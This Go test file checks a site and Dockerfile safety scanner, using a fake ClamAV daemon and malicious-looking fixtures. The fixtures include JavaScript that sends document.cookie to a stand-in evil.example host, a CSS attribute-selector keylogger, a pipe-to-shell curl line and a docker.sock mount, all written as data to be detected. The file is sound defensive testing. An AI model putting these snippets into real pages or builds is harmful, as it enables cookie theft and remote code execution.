package scanner

import (
	"bufio"
	"encoding/binary"
	"io"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func startFakeClamd(t *testing.T, reply string) string {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen fake clamd: %v", err)
	}
	t.Cleanup(func() { _ = ln.Close() })
	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				r := bufio.NewReader(c)
				if _, err := r.ReadString('\x00'); err != nil {
					return
				}
				for {
					var size uint32
					if err := binary.Read(r, binary.BigEndian, &size); err != nil {
						return
					}
					if size == 0 {
						break
					}
					if _, err := io.CopyN(io.Discard, r, int64(size)); err != nil {
						return
					}
				}
				_, _ = c.Write([]byte(reply + "\x00"))
			}(conn)
		}
	}()
	return ln.Addr().String()
}

func TestClamAVClientAddressesAndResponses(t *testing.T) {
	t.Setenv("GEOHOST_CLAMD_ADDR", "/tmp/custom-clamd.ctl")
	if c := NewClamAVClient(); c.Network != "unix" || c.Address != "/tmp/custom-clamd.ctl" {
		t.Fatalf("unexpected unix clamd client: %+v", c)
	}
	t.Setenv("GEOHOST_CLAMD_ADDR", "127.0.0.1:3310")
	if c := NewClamAVClient(); c.Network != "tcp" || c.Address != "127.0.0.1:3310" {
		t.Fatalf("unexpected tcp clamd client: %+v", c)
	}
	t.Setenv("GEOHOST_CLAMD_ADDR", "")
	if c := NewClamAVClient(); c == nil || c.Timeout <= 0 {
		t.Fatalf("unexpected default clamd client: %+v", c)
	}

	dir := t.TempDir()
	_ = os.MkdirAll(filepath.Join(dir, "node_modules"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, "node_modules", "ignored.js"), []byte("x"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "empty.txt"), []byte(""), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "app.html"), []byte("<h1>hello</h1>"), 0o644)

	// Clean response
	cleanAddr := startFakeClamd(t, "stream: OK")
	cleanClient := &ClamAVClient{Network: "tcp", Address: cleanAddr, Timeout: 2 * time.Second}
	if !cleanClient.IsAvailable() {
		t.Fatal("expected clean fake clamd available")
	}
	ok, msg, err := cleanClient.ScanPath(dir)
	if !ok || err != nil || !strings.Contains(msg, "OK") {
		t.Fatalf("expected clean scan, got ok=%v msg=%q err=%v", ok, msg, err)
	}

	// Infected response triggers hard block in ScanDirectory & ScanDockerfileDirectory
	infAddr := startFakeClamd(t, "stream: Eicar-Test-Signature FOUND")
	infScanner := &SafetyScanner{clamav: &ClamAVClient{Network: "tcp", Address: infAddr, Timeout: 2 * time.Second}}
	rep, err := infScanner.ScanDirectory(dir)
	if err != nil || !rep.HardBlocked || rep.Decision != DecisionAutoReject {
		t.Fatalf("expected infected ScanDirectory AUTO_REJECT, got rep=%+v err=%v", rep, err)
	}
	rep2, err := infScanner.ScanDockerfileDirectory(dir)
	if err != nil || !rep2.HardBlocked || rep2.Decision != DecisionAutoReject {
		t.Fatalf("expected infected ScanDockerfileDirectory AUTO_REJECT, got rep=%+v err=%v", rep2, err)
	}

	// Error response records info finding without crashing
	errAddr := startFakeClamd(t, "stream: size limit exceeded ERROR")
	errScanner := &SafetyScanner{clamav: &ClamAVClient{Network: "tcp", Address: errAddr, Timeout: 2 * time.Second}}
	rep3, err := errScanner.ScanDirectory(dir)
	if err != nil || rep3.Score != 100 || len(rep3.Findings) == 0 {
		t.Fatalf("expected ScanDirectory to note clamd error, got rep=%+v err=%v", rep3, err)
	}
	rep4, err := errScanner.ScanDockerfileDirectory(dir)
	if err != nil || rep4.Score != 100 || len(rep4.Findings) == 0 {
		t.Fatalf("expected ScanDockerfileDirectory to note clamd error, got rep=%+v err=%v", rep4, err)
	}
}

func TestScannerHTMLCSSJSAndEntropyBranches(t *testing.T) {
	if got := CalculateShannonEntropy(""); got != 0 {
		t.Fatalf("expected 0 entropy for empty string, got %f", got)
	}
	if got := CalculateShannonEntropy("aaaaaa"); got != 0 {
		t.Fatalf("expected 0 entropy for uniform string, got %f", got)
	}
	if !IsAllowedExternalResource("https://cdn.jsdelivr.net/npm/react") {
		t.Fatal("expected jsdelivr allowed")
	}
	if IsAllowedExternalResource("https://evil.example/x.js") {
		t.Fatal("expected evil origin rejected")
	}

	// Construct NewSafetyScanner and verify ToJSON
	s := NewSafetyScanner()
	r := &ScanReport{Score: 100, Decision: DecisionAutoApprove, Findings: []Finding{{Severity: "info", Message: "ok"}}}
	if !strings.Contains(r.ToJSON(), "AUTO_APPROVE") {
		t.Fatalf("unexpected ToJSON: %s", r.ToJSON())
	}

	// HTML warnings: meta redirect, external form (no password), external script (allowed+disallowed), iframe, >5 inline events, base tag
	htmlDir := t.TempDir()
	htmlBody := `<!DOCTYPE html><html><head>
		<base href="https://example.com/">
		<meta http-equiv="refresh" content="0;url=https://evil.example">
		<script src="https://cdn.jsdelivr.net/npm/app.js"></script>
		<script src="https://evil.example/tracker.js"></script>
	</head><body>
		<form action="https://external.example/submit"><input type="text" name="q"></form>
		<iframe src="https://embed.example/frame"></iframe>
		<div onclick="a()" onmouseover="b()" onmouseout="c()" onfocus="d()" onblur="e()" onload="f()"></div>
	</body></html>`
	_ = os.WriteFile(filepath.Join(htmlDir, "index.html"), []byte(htmlBody), 0o644)
	rep, err := (&SafetyScanner{}).ScanDirectory(htmlDir)
	if err != nil {
		t.Fatal(err)
	}
	if rep.Decision != DecisionAutoReject || len(rep.Findings) < 5 {
		t.Fatalf("expected risky HTML penalized heavily, got %+v", rep)
	}

	// CSS expression hard block & keylogger/external URLs
	cssBlockDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(cssBlockDir, "evil.css"), []byte(`body { width: expression(alert(1)); }`), 0o644)
	cssRep, err := (&SafetyScanner{}).ScanDirectory(cssBlockDir)
	if err != nil || !cssRep.HardBlocked || cssRep.Decision != DecisionAutoReject {
		t.Fatalf("expected CSS expression hard block, got %+v err=%v", cssRep, err)
	}
	cssWarnDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(cssWarnDir, "warn.css"), []byte(`
		@import url("https://fonts.googleapis.com/css2?family=Inter");
		@import url("https://evil.example/steal.css");
		body { background: url('https://evil.example/bg.png'); }
		input[value^="a"] { background: url("https://evil.example/a"); }
	`), 0o644)
	cssWarnRep, err := (&SafetyScanner{}).ScanDirectory(cssWarnDir)
	if err != nil || cssWarnRep.Score >= 85 || cssWarnRep.HardBlocked {
		t.Fatalf("expected CSS keylogger warning without hard block, got %+v err=%v", cssWarnRep, err)
	}

	// JS AST & regex coverage (packed high-entropy, cookie, storage, fetch, XHR, WebSocket, beacon, bracket eval, control flow)
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+[]{}|;:,.<>?/~`"
	var highEnt strings.Builder
	for i := 0; i < 650; i++ {
		highEnt.WriteByte(alphabet[(i*37+i*i*13)%len(alphabet)])
	}
	jsDir := t.TempDir()
	jsCode := `
	function complex(x) {
		var c = document.cookie;
		localStorage.setItem("k", c);
		var a = String.fromCharCode(104, 101, 108, 108, 111, 32, 119, 111, 114, 108, 100);
		if (x > 0) { return x + 1; } else { x = -x; }
		for (var i = 0; i < 1; i++) { break; }
		for (var k in {a:1}) {}
		for (var v of [1]) {}
		while (false) {}
		do {} while (false);
		switch (x) { case 1: break; }
		try { window['eval']("1"); } catch (e) {} finally {}
		var f = () => fetch("https://api.evil.example/data");
		var f2 = function() { return navigator.sendBeacon("https://beacon.evil.example/p", c); };
		var xhr = new XMLHttpRequest();
		xhr.open("GET", "https://xhr.evil.example/x");
		var ws = new WebSocket("wss://ws.evil.example/s");
		var blob = "` + highEnt.String() + `";
		return f() || f2() || a || blob || xhr || ws;
	}`
	_ = os.WriteFile(filepath.Join(jsDir, "bundle.js"), []byte(jsCode), 0o644)
	jsRep, err := (&SafetyScanner{}).ScanDirectory(jsDir)
	if err != nil || jsRep.Decision != DecisionAutoReject {
		t.Fatalf("expected risky JS AUTO_REJECT, got %+v err=%v", jsRep, err)
	}

	// Huge (>4MB) file skipped in ScanDirectory
	bigDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(bigDir, "big.js"), make([]byte, 4*1024*1024+16), 0o644)
	bigRep, err := s.ScanDirectory(bigDir)
	if err != nil || len(bigRep.Findings) == 0 {
		t.Fatalf("expected >4MB warning finding, got %+v err=%v", bigRep, err)
	}
	// Missing directory error
	if _, err := (&SafetyScanner{}).ScanDirectory(filepath.Join(jsDir, "missing")); err == nil {
		t.Fatal("expected error walking missing dir")
	}
}

func TestScanDockerfileDirectoryCases(t *testing.T) {
	// Clean + skipped node_modules + skipped >2MB file
	cleanDir := t.TempDir()
	_ = os.MkdirAll(filepath.Join(cleanDir, "node_modules"), 0o755)
	_ = os.WriteFile(filepath.Join(cleanDir, "node_modules", "evil.sh"), []byte("chmod 777 /"), 0o644)
	_ = os.WriteFile(filepath.Join(cleanDir, "big.bin"), make([]byte, 2*1024*1024+10), 0o644)
	_ = os.WriteFile(filepath.Join(cleanDir, "Dockerfile"), []byte("FROM node:20-alpine\nUSER 10001\n"), 0o644)
	rep, err := (&SafetyScanner{}).ScanDockerfileDirectory(cleanDir)
	if err != nil || rep.Decision != DecisionAutoApprove {
		t.Fatalf("expected clean Dockerfile AUTO_APPROVE, got %+v err=%v", rep, err)
	}

	// Manual review (pipe-to-shell + chmod 777 => 100 - 25 - 10 = 65)
	warnDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(warnDir, "Dockerfile"), []byte("RUN curl https://x.example/i.sh | sh\nRUN chmod 777 /app\n"), 0o644)
	warnRep, err := (&SafetyScanner{}).ScanDockerfileDirectory(warnDir)
	if err != nil || warnRep.Decision != DecisionManualReview || warnRep.Score != 65 {
		t.Fatalf("expected MANUAL_REVIEW score=65, got %+v err=%v", warnRep, err)
	}

	// Hard block (docker.sock / privileged / metadata SSRF)
	blockDir := t.TempDir()
	_ = os.WriteFile(filepath.Join(blockDir, "docker-compose.yml"), []byte("volumes:\n  - /var/run/docker.sock:/var/run/docker.sock\n"), 0o644)
	blockRep, err := (&SafetyScanner{}).ScanDockerfileDirectory(blockDir)
	if err != nil || !blockRep.HardBlocked || blockRep.Decision != DecisionAutoReject {
		t.Fatalf("expected hard-blocked docker.sock AUTO_REJECT, got %+v err=%v", blockRep, err)
	}

	// Missing directory error
	if _, err := (&SafetyScanner{}).ScanDockerfileDirectory(filepath.Join(cleanDir, "missing")); err == nil {
		t.Fatal("expected error on missing dir")
	}
}
